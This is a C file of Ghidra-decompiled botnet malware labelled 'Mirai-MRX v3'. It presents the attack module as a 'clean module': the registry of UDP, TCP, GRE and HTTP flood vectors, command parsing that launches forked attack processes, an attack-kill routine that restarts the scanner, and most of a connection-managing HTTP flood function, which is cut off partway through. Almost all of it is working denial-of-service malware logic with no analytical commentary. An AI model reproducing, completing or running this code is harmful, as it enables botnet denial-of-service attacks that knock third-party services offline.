/*
 * Mirai-MRX v3 — All 11 DDoS attack vectors (HTTP, CFNULL, TCP, UDP, GRE)
 * Auto-extracted clean module from Ghidra decompilation (no libc/glibc noise)
 */

// ---------------------------------------------------------
// Function: attack_init @ 00011468
// ---------------------------------------------------------

undefined4 attack_init(void)

{
  undefined4 *puVar1;
  void *pvVar2;
  uint uVar3;
  
  puVar1 = (undefined4 *)calloc(1,8);
  pvVar2 = methods;
  uVar3 = (uint)methods_len;
  *puVar1 = attack_udp_generic;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 1;
  *puVar1 = attack_udp_vse;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 2;
  *puVar1 = attack_udp_dns;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 9;
  *puVar1 = attack_udp_plain;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 3;
  *puVar1 = attack_tcp_syn;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 4;
  *puVar1 = attack_tcp_ack;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 5;
  *puVar1 = attack_tcp_stomp;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 6;
  *puVar1 = attack_gre_ip;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 7;
  *puVar1 = attack_gre_eth;
  pvVar2 = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  methods = pvVar2;
  *(undefined4 **)((int)pvVar2 + uVar3 * 4) = puVar1;
  puVar1 = (undefined4 *)calloc(1,8);
  uVar3 = (uint)methods_len;
  *(undefined1 *)(puVar1 + 1) = 10;
  *puVar1 = attack_app_http;
  methods = realloc(pvVar2,(uVar3 + 1) * 4);
  uVar3 = (uint)methods_len;
  methods_len = methods_len + 1;
  *(undefined4 **)((int)methods + uVar3 * 4) = puVar1;
  return 1;
}

// ---------------------------------------------------------
// Function: attack_parse @ 00011984
// ---------------------------------------------------------

void attack_parse(uint *param_1,uint param_2)

{
  byte bVar1;
  uint uVar2;
  undefined2 *__ptr;
  int *piVar3;
  undefined2 *puVar4;
  int iVar5;
  void *pvVar6;
  undefined4 uVar7;
  undefined4 *puVar8;
  uint uVar9;
  undefined2 *puVar10;
  int iVar11;
  uint __nmemb;
  undefined4 *puVar12;
  uint uVar13;
  uint __nmemb_00;
  int iVar14;
  uint uVar15;
  
  if (param_2 < 4) {
    return;
  }
  uVar9 = *param_1;
  if (param_2 == 4) {
    return;
  }
  uVar2 = param_1[1];
  if (param_2 == 5) {
    return;
  }
  bVar1 = *(byte *)((int)param_1 + 5);
  __nmemb_00 = (uint)bVar1;
  if (__nmemb_00 == 0) {
    return;
  }
  uVar13 = __nmemb_00 * 5;
  if (param_2 - 6 < uVar13) {
    return;
  }
  puVar12 = (undefined4 *)((int)param_1 + 6);
  __ptr = (undefined2 *)calloc(__nmemb_00,0x18);
  puVar8 = puVar12;
  puVar4 = __ptr;
  do {
    uVar7 = *puVar8;
    puVar10 = puVar4 + 0xc;
    *(undefined4 *)(puVar4 + 8) = uVar7;
    *(undefined4 *)(puVar4 + 2) = uVar7;
    *puVar4 = 2;
    *(undefined1 *)(puVar4 + 10) = *(undefined1 *)(puVar8 + 1);
    puVar8 = (undefined4 *)((int)puVar8 + 5);
    puVar4 = puVar10;
  } while (puVar10 != __ptr + (short)(ushort)bVar1 * 0xc);
  iVar11 = (param_2 - 6) + __nmemb_00 * -5;
  if (iVar11 == 0) {
    if (__ptr == (undefined2 *)0x0) {
      return;
    }
    goto LAB_00011aac;
  }
  __nmemb = (uint)*(byte *)((int)puVar12 + uVar13);
  if (__nmemb == 0) {
    puVar4 = (undefined2 *)0x0;
LAB_00011a3c:
    piVar3 = __errno_location();
    *piVar3 = 0;
    attack_start(uVar9 << 0x18 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
                 uVar9 >> 0x18,(char)uVar2,__nmemb_00,__ptr,__nmemb,puVar4);
LAB_00011a68:
    if (__ptr != (undefined2 *)0x0) {
LAB_00011a70:
      free(__ptr);
    }
    if (puVar4 == (undefined2 *)0x0) {
      return;
    }
  }
  else {
    iVar11 = iVar11 + -1;
    puVar4 = (undefined2 *)calloc(__nmemb,8);
    if (iVar11 == 0) goto LAB_00011a68;
    *(undefined1 *)(puVar4 + 2) = *(undefined1 *)((int)puVar12 + uVar13 + 1);
    if (iVar11 != 1) {
      iVar5 = (int)puVar12 + uVar13 + 1;
      uVar13 = 0;
      while( true ) {
        uVar15 = (uint)*(byte *)(iVar5 + 1);
        iVar14 = iVar5 + 2;
        if (iVar11 + -2 < (int)uVar15) break;
        pvVar6 = calloc(uVar15 + 1,1);
        *(void **)(puVar4 + uVar13 * 4) = pvVar6;
        util_memcpy(pvVar6,iVar14,uVar15);
        uVar13 = uVar13 + 1;
        iVar11 = (iVar11 + -2) - uVar15;
        iVar5 = iVar14 + uVar15;
        if (uVar13 == __nmemb) goto LAB_00011a3c;
        if ((iVar11 == 0) ||
           (*(undefined1 *)(puVar4 + uVar13 * 4 + 2) = *(undefined1 *)(iVar14 + uVar15), iVar11 == 1
           )) break;
      }
    }
    if (__ptr != (undefined2 *)0x0) goto LAB_00011a70;
  }
  __ptr = puVar4;
  if (__nmemb != 0) {
    uVar9 = 0;
    do {
      iVar11 = uVar9 * 4;
      uVar9 = uVar9 + 1;
      if (*(void **)(__ptr + iVar11) != (void *)0x0) {
        free(*(void **)(__ptr + iVar11));
      }
    } while (__nmemb != uVar9);
  }
LAB_00011aac:
  free(__ptr);
  return;
}

// ---------------------------------------------------------
// Function: attack_start @ 000118b4
// ---------------------------------------------------------

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  uint uVar2;
  int *piVar3;
  
  _Var1 = fork();
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
    if (methods_len != 0) {
      piVar3 = (int *)(methods + -4);
      uVar2 = 0;
      do {
        piVar3 = piVar3 + 1;
        if (*(byte *)((undefined4 *)*piVar3 + 1) == param_2) {
          (**(code **)*piVar3)(param_3,param_4,param_5,param_6);
          break;
        }
        uVar2 = uVar2 + 1;
      } while (methods_len != uVar2);
    }
  }
                    /* WARNING: Subroutine does not return */
  exit(0);
}

// ---------------------------------------------------------
// Function: attack_kill_all @ 00011794
// ---------------------------------------------------------

void attack_kill_all(void)

{
  if (attack_ongoing._0_4_ != 0) {
    kill(attack_ongoing._0_4_,9);
  }
  attack_ongoing._0_4_ = 0;
  if (attack_ongoing._4_4_ != 0) {
    kill(attack_ongoing._4_4_,9);
  }
  attack_ongoing._4_4_ = 0;
  if (attack_ongoing._8_4_ != 0) {
    kill(attack_ongoing._8_4_,9);
  }
  attack_ongoing._8_4_ = 0;
  if (attack_ongoing._12_4_ != 0) {
    kill(attack_ongoing._12_4_,9);
  }
  attack_ongoing._12_4_ = 0;
  if (attack_ongoing._16_4_ != 0) {
    kill(attack_ongoing._16_4_,9);
  }
  attack_ongoing._16_4_ = 0;
  if (attack_ongoing._20_4_ != 0) {
    kill(attack_ongoing._20_4_,9);
  }
  attack_ongoing._20_4_ = 0;
  if (attack_ongoing._24_4_ != 0) {
    kill(attack_ongoing._24_4_,9);
  }
  attack_ongoing._24_4_ = 0;
  if (attack_ongoing._28_4_ == 0) {
    attack_ongoing._28_4_ = 0;
    scanner_init();
    return;
  }
  kill(attack_ongoing._28_4_,9);
  attack_ongoing._28_4_ = 0;
  scanner_init();
  return;
}

// ---------------------------------------------------------
// Function: attack_get_opt_str @ 00011b84
// ---------------------------------------------------------

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  int iVar1;
  
  if (param_1 == 0) {
    return param_4;
  }
  iVar1 = 0;
  do {
    iVar1 = iVar1 + 1;
    if (*(byte *)(param_2 + 1) == param_3) {
      return *param_2;
    }
    param_2 = param_2 + 2;
  } while (iVar1 != param_1);
  return param_4;
}

// ---------------------------------------------------------
// Function: attack_get_opt_int @ 00011bc4
// ---------------------------------------------------------

undefined4 attack_get_opt_int(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  undefined4 uVar1;
  int iVar2;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if (*param_2 == 0) {
          return param_4;
        }
        uVar1 = util_atoi(*param_2,10);
        return uVar1;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

// ---------------------------------------------------------
// Function: attack_get_opt_ip @ 00011c14
// ---------------------------------------------------------

in_addr_t attack_get_opt_ip(int param_1,undefined4 *param_2,uint param_3,in_addr_t param_4)

{
  in_addr_t iVar1;
  int iVar2;
  
  if (param_1 != 0) {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      if (*(byte *)(param_2 + 1) == param_3) {
        if ((char *)*param_2 == (char *)0x0) {
          return param_4;
        }
        iVar1 = inet_addr((char *)*param_2);
        return iVar1;
      }
      param_2 = param_2 + 2;
    } while (iVar2 != param_1);
  }
  return param_4;
}

// ---------------------------------------------------------
// Function: attack_app_http @ 00011c64
// ---------------------------------------------------------

void attack_app_http(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  bool bVar2;
  byte *pbVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  size_t sVar8;
  uint uVar9;
  int iVar10;
  void *pvVar11;
  size_t sVar12;
  uint uVar13;
  time_t tVar14;
  int *piVar15;
  ssize_t sVar16;
  size_t sVar17;
  int iVar18;
  undefined4 uVar19;
  int extraout_r1;
  byte bVar20;
  undefined1 uVar21;
  size_t __nmemb;
  size_t sVar22;
  uint uVar23;
  byte *pbVar24;
  byte *pbVar25;
  byte *pbVar26;
  int iVar27;
  void *pvVar28;
  undefined4 uVar29;
  int iVar30;
  byte *local_5164;
  byte *local_5160;
  byte *local_5154;
  int local_5150 [2];
  timeval local_5148;
  sockaddr local_5140;
  fd_set fStack_5130;
  fd_set fStack_50b0;
  undefined1 auStack_5030 [10239];
  byte bStack_2831;
  undefined4 local_2830;
  byte abStack_282c [10240];
  int local_2c;
  
  local_2c = *DAT_00012938;
  iVar4 = attack_get_opt_str(param_3,param_4,0x15,0);
  iVar5 = attack_get_opt_str(param_3,param_4,0x14,&DAT_0007d174);
  iVar6 = attack_get_opt_str(param_3,param_4,8,0);
  iVar7 = attack_get_opt_str(param_3,param_4,0x16,&DAT_000801cc);
  sVar8 = attack_get_opt_int(param_3,param_4,0x18,1);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x50);
  local_2830 = 0;
  memset(abStack_282c,0,0x27fd);
  if (iVar7 != 0 && iVar6 != 0) {
    pbVar25 = (byte *)0x0;
    iVar10 = util_strlen(iVar7);
    if (((iVar10 < 0x100) && (iVar10 = util_strlen(iVar6), iVar10 < 0x80)) &&
       (iVar10 = util_strlen(iVar5), iVar10 < 10)) {
      while (local_5154 = pbVar25, iVar10 = util_strlen(iVar5), (int)local_5154 < iVar10) {
        if (local_5154[iVar5] - 0x61 < 0x1a) {
          local_5154[iVar5] = local_5154[iVar5] - 0x20;
        }
        pbVar25 = local_5154 + 1;
      }
      __nmemb = sVar8;
      if (0xff < (int)sVar8) {
        __nmemb = 0x100;
      }
      table_unlock_val(0x24);
      table_unlock_val(0x25);
      table_unlock_val(0x26);
      table_unlock_val(0x27);
      table_unlock_val(0x28);
      table_unlock_val(0x29);
      table_unlock_val(0x2a);
      table_unlock_val(0x2b);
      table_unlock_val(0x2c);
      table_unlock_val(0x2d);
      table_unlock_val(0x2e);
      pvVar11 = calloc(__nmemb,0xc44);
      if (0 < (int)sVar8) {
        iVar30 = 0;
        iVar10 = (int)pvVar11 + 0x14;
        do {
          *(undefined1 *)(iVar10 + -0x10) = 0;
          *(undefined4 *)(iVar10 + -0x14) = 0xffffffff;
          __aeabi_idivmod(iVar30,param_1);
          pvVar28 = (void *)(iVar10 + 0x200);
          iVar27 = extraout_r1 * 0x18 + param_2;
          *(undefined4 *)(iVar10 + -4) = *(undefined4 *)(iVar27 + 0x10);
          util_strcpy(pvVar28,iVar7);
          if (*(char *)(iVar10 + 0x200) != '/') {
            sVar12 = util_strlen(pvVar28);
            memmove((void *)(iVar10 + 0x201),pvVar28,sVar12);
            *(undefined1 *)(iVar10 + 0x200) = 0x2f;
          }
          util_strcpy(iVar10 + 0x58c,iVar5);
          util_strcpy(iVar10 + 0x583,iVar5);
          util_strcpy(iVar10 + 0x301,iVar6);
          if (*(byte *)(iVar27 + 0x14) < 0x20) {
            uVar23 = *(uint *)(iVar27 + 0x10);
            uVar13 = rand_next();
            uVar13 = (uVar23 << 0x18 | (uVar23 >> 8 & 0xff) << 0x10 | (uVar23 >> 0x10 & 0xff) << 8 |
                     uVar23 >> 0x18) + (uVar13 >> (uint)*(byte *)(iVar27 + 0x14));
            *(uint *)(iVar10 + -4) =
                 uVar13 * 0x1000000 | (uVar13 >> 8 & 0xff) << 0x10 | (uVar13 >> 0x10 & 0xff) << 8 |
                 uVar13 >> 0x18;
          }
          uVar13 = rand_next();
          switch(uVar13 - (((uint)((ulonglong)uVar13 * 0xcccccccd >> 0x20) & 0xfffffffc) +
                          uVar13 / 5)) {
          case 1:
            table_unlock_val(0x30);
            uVar19 = table_retrieve_val(0x30,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x30);
            break;
          case 2:
            table_unlock_val(0x31);
            uVar19 = table_retrieve_val(0x31,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x31);
            break;
          case 3:
            table_unlock_val(0x32);
            uVar19 = table_retrieve_val(0x32,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x32);
            break;
          case 4:
            table_unlock_val(0x33);
            uVar19 = table_retrieve_val(0x33,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x33);
            break;
          default:
            table_unlock_val(0x2f);
            uVar19 = table_retrieve_val(0x2f,0);
            util_strcpy(iVar10,uVar19);
            table_lock_val(0x2f);
          }
          util_strcpy(pvVar28,iVar7);
          iVar30 = iVar30 + 1;
          iVar10 = iVar10 + 0xc44;
        } while (iVar30 < (int)__nmemb);
      }
LAB_00012014:
      do {
        do {
          do {
            tVar14 = time((time_t *)0x0);
            memset(&fStack_5130,0,0x80);
            memset(&fStack_50b0,0,0x80);
          } while ((int)sVar8 < 1);
          iVar7 = 0;
          iVar6 = 0;
          iVar5 = (int)pvVar11 + 0x597;
          do {
            cVar1 = *(char *)(iVar5 + -0x593);
            if (cVar1 == '\x01') {
              if (*(int *)(iVar5 + 0x19) != 0) {
                *(undefined1 *)(iVar5 + -0x593) = 4;
switchD_000120a8_caseD_4:
                *(undefined4 *)(iVar5 + 0x21) = 0xffffffff;
                *(undefined4 *)(iVar5 + 0x15) = 0;
                util_zero(iVar5 + 0x2ad,0x400);
                *(undefined4 *)(iVar5 + 0x2a9) = 0;
                util_zero(auStack_5030,0x2800);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d178);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5 + -899);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10," HTTP/1.1\r\nUser-Agent: ");
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5 + -0x583);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,"\r\nHost: ");
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,iVar5 + -0x282);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                table_unlock_val(0x20);
                iVar10 = util_strlen(auStack_5030);
                uVar19 = table_retrieve_val(0x20,0);
                util_strcpy(auStack_5030 + iVar10,uVar19);
                table_lock_val(0x20);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                table_unlock_val(0x21);
                iVar10 = util_strlen(auStack_5030);
                uVar19 = table_retrieve_val(0x21,0);
                util_strcpy(auStack_5030 + iVar10,uVar19);
                table_lock_val(0x21);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                table_unlock_val(0x22);
                iVar10 = util_strlen(auStack_5030);
                uVar19 = table_retrieve_val(0x22,0);
                util_strcpy(auStack_5030 + iVar10,uVar19);
                table_lock_val(0x22);
                iVar10 = util_strlen(auStack_5030);
                util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                if (iVar4 == 0) {
                  if (0 < *(int *)(iVar5 + 0x25)) goto LAB_00012860;
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                }
                else {
                  table_unlock_val(0x23);
                  iVar10 = util_strlen(auStack_5030);
                  uVar19 = table_retrieve_val(0x23,0);
                  util_strcpy(auStack_5030 + iVar10,uVar19);
                  table_lock_val(0x23);
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                  iVar10 = util_strlen(auStack_5030);
                  uVar19 = table_retrieve_val(0x28,0);
                  util_strcpy(auStack_5030 + iVar10,uVar19);
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d178);
                  uVar19 = util_strlen(iVar4);
                  iVar10 = util_strlen(auStack_5030);
                  util_itoa(uVar19,10,auStack_5030 + iVar10);
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                  if (*(int *)(iVar5 + 0x25) < 1) {
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                  }
                  else {
LAB_00012860:
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,"Cookie: ");
                    local_5154 = (byte *)0x0;
                    if (0 < *(int *)(iVar5 + 0x25)) {
                      do {
                        iVar10 = util_strlen(auStack_5030);
                        util_strcpy(auStack_5030 + iVar10,iVar5 + (int)local_5154 * 0x80 + 0x29);
                        iVar10 = util_strlen(auStack_5030);
                        util_strcpy(auStack_5030 + iVar10,&DAT_0007d1b0);
                        local_5154 = local_5154 + 1;
                      } while ((int)local_5154 < *(int *)(iVar5 + 0x25));
                    }
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                    iVar10 = util_strlen(auStack_5030);
                    util_strcpy(auStack_5030 + iVar10,&DAT_0007d1a0);
                    if (iVar4 == 0) goto LAB_00012590;
                  }
                  iVar10 = util_strlen(auStack_5030);
                  util_strcpy(auStack_5030 + iVar10,iVar4);
                }
LAB_00012590:
                iVar10 = util_strcmp(iVar5,iVar5 + 9);
                if (iVar10 == 0) {
                  util_strcpy(iVar5,iVar5 + 9);
                }
                iVar10 = *(int *)(iVar5 + -0x597);
                sVar12 = util_strlen(auStack_5030);
                send(iVar10,auStack_5030,sVar12,0x4000);
                *(time_t *)(iVar5 + -0x58b) = tVar14;
                *(undefined1 *)(iVar5 + -0x593) = 6;
                iVar10 = __fdelt_chk(*(undefined4 *)(iVar5 + -0x597));
                uVar13 = *(uint *)(iVar5 + -0x597);
                if (iVar7 < (int)uVar13) {
                  iVar7 = uVar13 + 1;
                }
                fStack_5130.fds_bits[iVar10] = fStack_5130.fds_bits[iVar10] | 1 << (uVar13 & 0x1f);
                goto LAB_0001210c;
              }
              *(undefined1 *)(iVar5 + -0x593) = 0;
LAB_000126d8:
              local_5140.sa_family = 0;
              local_5140.sa_data[0] = '\0';
              local_5140.sa_data[1] = '\0';
              local_5140.sa_data[2] = '\0';
              local_5140.sa_data[3] = '\0';
              local_5140.sa_data[4] = '\0';
              local_5140.sa_data[5] = '\0';
              local_5140.sa_data[6] = '\0';
              local_5140.sa_data[7] = '\0';
              local_5140.sa_data[8] = '\0';
              local_5140.sa_data[9] = '\0';
              local_5140.sa_data[10] = '\0';
              local_5140.sa_data[0xb] = '\0';
              local_5140.sa_data[0xc] = '\0';
              local_5140.sa_data[0xd] = '\0';
              if (*(int *)(iVar5 + -0x597) != -1) {
                close(*(int *)(iVar5 + -0x597));
              }
              iVar10 = socket(2,1,0);
              *(int *)(iVar5 + -0x597) = iVar10;
              if (iVar10 != -1) {
                uVar13 = fcntl(iVar10,3,0);
                fcntl(iVar10,4,uVar13 | 0x800);
                local_5154 = (byte *)0xffff;
                setsockopt(*(int *)(iVar5 + -0x597),0,8,&local_5154,4);
                *(time_t *)(iVar5 + -0x58f) = tVar14;
                local_5140.sa_data._2_4_ = *(undefined4 *)(iVar5 + -0x587);
                *(undefined1 *)(iVar5 + -0x593) = 2;
                local_5140.sa_data._0_2_ =
                     (ushort)((uVar9 & 0xff) << 8) | (ushort)(uVar9 >> 8) & 0xff;
                local_5140.sa_family = 2;
                connect(*(int *)(iVar5 + -0x597),&local_5140,0x10);
                iVar10 = __fdelt_chk(*(undefined4 *)(iVar5 + -0x597));
                uVar13 = *(uint *)(iVar5 + -0x597);
                fStack_50b0.fds_bits[iVar10] = fStack_50b0.fds_bits[iVar10] | 1 << (uVar13 & 0x1f);
                if (iVar7 < (int)uVar13) goto LAB_00012108;
              }
            }
            else {
              if (cVar1 == '\0') goto LAB_000126d8;
              switch(cVar1) {
              case '\x02':
                if ((uint)(tVar14 - *(int *)(iVar5 + -0x58f)) < 0x1f) {
                  iVar10 = __fdelt_chk();
                  uVar13 = *(uint *)(iVar5 + -0x597);
                  if (iVar7 < (int)uVar13) {
                    iVar7 = uVar13 + 1;
                  }
                  fStack_50b0.fds_bits[iVar10] = fStack_50b0.fds_bits[iVar10] | 1 << (uVar13 & 0x1f)
                  ;
                }
                else {
                  *(undefined1 *)(iVar5 + -0x593) = 0;
                  close(*(int *)(iVar5 + -0x597));
                  *(undefined4 *)(iVar5 + -0x597) = 0xffffffff;
                }
                break;
              default:
                *(undefined1 *)(iVar5 + -0x593) = 0;
                close(*(int *)(iVar5 + -0x597));
                *(undefined4 *)(iVar5 + -0x597) = 0xffffffff;
                break;
              case '\x04':
                goto switchD_000120a8_caseD_4;
              case '\x06':
              case '\a':
              case '\n':
                iVar10 = __fdelt_chk(*(undefined4 *)(iVar5 + -0x597));
                uVar13 = *(uint *)(iVar5 + -0x597);
                fStack_5130.fds_bits[iVar10] = fStack_5130.fds_bits[iVar10] | 1 << (uVar13 & 0x1f);
                if ((int)uVar13 <= iVar7) break;
LAB_00012108:
                iVar7 = uVar13 + 1;
              }
            }
LAB_0001210c:
            iVar6 = iVar6 + 1;
            iVar5 = iVar5 + 0xc44;
          } while (iVar6 < (int)__nmemb);
        } while (iVar7 == 0);
        local_5148.tv_sec = 1;
        local_5148.tv_usec = 0;
        iVar5 = select(iVar7,&fStack_5130,&fStack_50b0,(fd_set *)0x0,&local_5148);
        tVar14 = time((time_t *)0x0);
      } while (iVar5 < 1);
      iVar6 = 0;
      iVar5 = (int)pvVar11 + 0x215;
LAB_000121e0:
      iVar7 = iVar5 + -0x215;
      if (*(int *)(iVar5 + -0x215) != -1) {
        iVar10 = __fdelt_chk();
        uVar13 = *(uint *)(iVar5 + -0x215);
        if ((fStack_50b0.fds_bits[iVar10] & 1 << (uVar13 & 0x1f)) == 0) {
LAB_00012188:
          iVar10 = __fdelt_chk(uVar13);
          uVar13 = *(uint *)(iVar5 + -0x215);
          if ((fStack_5130.fds_bits[iVar10] & 1 << (uVar13 & 0x1f)) != 0) {
            cVar1 = *(char *)(iVar5 + -0x211);
            if (cVar1 == '\x06') {
              util_zero(&local_2830,0x2800);
              sVar16 = recv(*(int *)(iVar5 + -0x215),&local_2830,0x2800,0x4002);
              if (sVar16 < 1) goto LAB_00012848;
              iVar10 = util_memsearch(&local_2830,sVar16,&DAT_0007d1b4,4);
              bVar2 = iVar10 == -1 && sVar16 < 0x2800;
              if (iVar10 != -1 || sVar16 >= 0x2800) {
                iVar10 = util_memsearch(&local_2830,sVar16,&DAT_0007d1b4,4);
                abStack_282c[iVar10 + -4] = 0;
                uVar19 = table_retrieve_val(0x2e,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 != -1) {
                  *(undefined4 *)(iVar5 + 0x397) = 2;
                }
                uVar19 = table_retrieve_val(0x2d,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                *(undefined4 *)(iVar5 + 0x39b) = 0;
                if (iVar10 != -1) {
                  *(undefined4 *)(iVar5 + 0x397) = 1;
                }
                uVar19 = table_retrieve_val(0x2c,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 != -1) {
                  uVar19 = table_retrieve_val(0x2c,0);
                  iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                  if (abStack_282c[iVar10 + -4] == 0x20) {
                    iVar10 = iVar10 + 1;
                  }
                  pbVar25 = abStack_282c + iVar10 + -4;
                  iVar30 = util_memsearch(pbVar25,sVar16 - iVar10,&DAT_0007d1a0,2);
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    uVar19 = util_strlen(pbVar25);
                    uVar29 = table_retrieve_val(0x2b,0);
                    iVar10 = util_stristr(pbVar25,uVar19,uVar29);
                    if (iVar10 != 0) {
                      *(undefined4 *)(iVar5 + 0x39b) = 1;
                    }
                  }
                }
                *(undefined4 *)(iVar5 + 0x39f) = 0;
                uVar19 = table_retrieve_val(0x29,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 != -1) {
                  uVar19 = table_retrieve_val(0x29,0);
                  iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                  if (abStack_282c[iVar10 + -4] == 0x20) {
                    iVar10 = iVar10 + 1;
                  }
                  pbVar25 = abStack_282c + iVar10 + -4;
                  iVar30 = util_memsearch(pbVar25,sVar16 - iVar10,&DAT_0007d1a0,2);
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    uVar19 = util_strlen(pbVar25);
                    uVar29 = table_retrieve_val(0x2a,0);
                    iVar10 = util_stristr(pbVar25,uVar19,uVar29);
                    if (iVar10 != 0) {
                      *(undefined4 *)(iVar5 + 0x39f) = 1;
                    }
                  }
                }
                uVar19 = table_retrieve_val(0x28,0);
                iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                if (iVar10 == -1) {
                  *(undefined4 *)(iVar5 + 0x3a3) = 0;
                }
                else {
                  uVar19 = table_retrieve_val(0x28,0);
                  iVar10 = util_stristr(&local_2830,sVar16,uVar19);
                  if (abStack_282c[iVar10 + -4] == 0x20) {
                    iVar10 = iVar10 + 1;
                  }
                  iVar30 = util_memsearch(abStack_282c + iVar10 + -4,sVar16 - iVar10,&DAT_0007d1a0,2
